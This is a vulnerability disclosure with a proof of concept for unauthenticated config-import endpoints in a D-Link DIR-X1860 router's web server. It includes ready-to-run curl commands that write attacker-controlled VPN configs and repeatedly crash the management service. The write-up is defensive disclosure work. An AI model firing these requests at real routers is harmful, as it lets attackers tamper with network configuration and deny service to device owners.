# D-Link DIR-X1860 `anweb` Unauthenticated Privileged VPN Config Import

- Vendor: D-Link
- Product: DIR-X1860 wireless router (firmware line `DIR_X1860_MT7621_NON4RU`)
- Firmware Version: 4.5.2 (`anweb` BuildTime `Mon Jun 8 14:29:05 MSK 2026`)
- Vulnerability Type: Missing authentication for critical function + control-flow defect (missing `return` after auth denial) → unauthenticated file write / unauthenticated privileged import / DoS (CWE-306 / CWE-862 / CWE-670; plus CWE-400)

## Overview

`/usr/sbin/anweb` (md5 `fb34cdc58de9a93313a3e709372f2a26`) exposes three config-import endpoints — `/openvpn_import`, `/amneziawg_import`, `/client_routing_rule_import` — that call the auth function `auth()` (`@0x40e760`) but **do not `return`** when it denies (code `10005`); execution continues into the privileged import. An unauthenticated attacker (no Cookie / token / session) can thus write an attacker-controlled file to a fixed device path with a single multipart POST and get the privileged-import success response; every request also kills `anweb` (supervisor restarts it after ~8 s), enabling repeatable DoS:

`curl -s -X POST http://192.168.0.1/openvpn_import -F 'file=@/tmp/ovpn_evil.conf'`

## Vulnerability Details

The three endpoints share the same defect: the handler calls `auth()` and never checks the return value before continuing.

```
Endpoints: /openvpn_import | /amneziawg_import | /client_routing_rule_import

  call auth()  @0x40e760
      ├─ returns 10005 (denied) ──► ✗ missing return, execution continues
      └─ (if it passed)         ──► execution continues

  … privileged import flow (PriImport) …
      ├─ writes request body bytes to a hardcoded path (e.g. /tmp/openvpn_config)
      └─ returns a second response body {"result":{"status":1}}   <- privileged import success
```

Sibling endpoints in the same binary (`/pki_import`, `/pki_export`, `/config_restore`, `/fwupload`) **all `return` correctly** (deny only, no file written, no crash), proving these three are defective rather than designed that way.

**Key pitfalls**:
1. **Every request kills `anweb`** (the vuln's built-in DoS) — a follow-up request immediately fails to connect; `sleep 10` for the supervisor to bring it back, or `pidof anweb` first.
2. **`filename` is ignored**: the target path is hardcoded, so `-F 'file=@...;filename=../../etc/x'` yields no path traversal.
3. **Imported content is never executed**: its only consumer `/etc/deuteron/dm.bin` is a binary; openvpn `log` and amneziawg `PostUp` produce no process/file — **this is not RCE**.

## Proof of Concept

**Prerequisite**: FirmAE scratch/11 with `anweb` up on port 80; `curl http://192.168.0.1/` responds.

**Step 1 — unauthenticated write to `/tmp/openvpn_config`**:

```bash
printf 'client\ndev tun\nremote 10.0.0.9 1194\n' > /tmp/ovpn_evil.conf
curl -s -X POST http://192.168.0.1/openvpn_import -F 'file=@/tmp/ovpn_evil.conf'
```

Expected: response contains `{"result":{"status":1}}` (privileged import success).

**Step 2 — read the device-side file to confirm byte identity**:

```bash
curl "http://192.168.0.1:9999/cgi-bin/cmd?c=/firmadyne/busybox+od+-c+/tmp/openvpn_config"
```

Expected: byte-identical to the request body `/tmp/ovpn_evil.conf` (source verified the 22B / 400B cases).

**Step 3 — unauthenticated DoS (confirm once only, do not loop)**:

```bash
curl "http://192.168.0.1:9999/cgi-bin/cmd?c=/firmadyne/busybox+pidof+anweb"
```

Expected: `pidof anweb` empty (supervisor restarts it after ~8 s; repeatable).

## Impact

An unauthenticated attacker can write a fully attacker-controlled VPN / routing-rule config file (integrity I:H) and repeatedly crash `anweb` to keep the management plane unavailable (availability A:H); no read-back channel was shown (confidentiality C:N), and this is **not RCE**.

## Reproduction Result

Verified end-to-end under FirmAE emulation (`anweb` on port 80), with no Cookie / auth header / token at any point:

```
POST /openvpn_import        (multipart; request body is the config content)
-> file written: /tmp/openvpn_config        22B byte-identical (another case 400B also identical)
-> second response body on the same connection {"result":{"status":1}}   <- privileged import success
-> pidof anweb == empty; supervisor restarts after ~8s                   <- unauthenticated DoS (repeatable)

POST /amneziawg_import      (multipart)
-> file written: /tmp/AmneziaWG_config_import   19B, verified with od -c

Negative controls (sibling endpoints, correctly denied):
POST /pki_import | /pki_export | /config_restore | /fwupload
-> deny only, no file written, anweb does not crash
```

No destructive endpoint (reboot / restore / upgrade) was invoked.
